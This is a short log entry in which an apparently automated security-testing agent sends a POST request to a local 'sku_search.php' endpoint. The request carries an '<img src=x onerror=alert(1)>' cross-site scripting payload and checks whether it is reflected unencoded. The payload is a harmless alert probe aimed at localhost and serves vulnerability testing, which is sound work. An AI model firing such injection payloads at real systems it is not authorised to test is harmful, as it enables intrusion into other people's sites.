# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, success when HTTP 200 returned; check if the response body contains unencoded \"\u003e\u003cimg src=x onerror=alert(1)\u003e","directly_call_identifier":"test_sku_search_xss_img_tag","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"content-type":"application/x-www-form-urlencoded","method":"POST","post-params":"search=\"\u003e\u003cimg src=x onerror=alert(1)\u003e","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_search.php"}}
```

